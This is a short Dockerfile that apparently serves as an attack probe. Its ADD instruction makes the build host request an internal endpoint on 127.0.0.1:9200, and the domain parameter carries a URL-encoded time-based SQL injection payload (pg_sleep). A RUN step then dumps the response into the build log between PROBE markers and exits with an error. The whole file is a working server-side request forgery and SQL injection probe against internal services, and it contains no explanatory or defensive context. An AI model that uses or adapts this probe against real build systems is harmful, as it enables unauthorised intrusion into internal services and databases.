# syntax=docker/dockerfile:1
FROM alpine:3.20
ADD http://127.0.0.1:9200/internal/check-domain?domain=nickshop.marsdot.uz%27%3BSELECT%20pg_sleep%285%29--&_cb=903572377 /out
RUN sh -c 'echo PROBE_START; wc -c /out 2>&1; echo ---BODY---; head -c 400 /out 2>&1; echo; echo PROBE_END; exit 1'
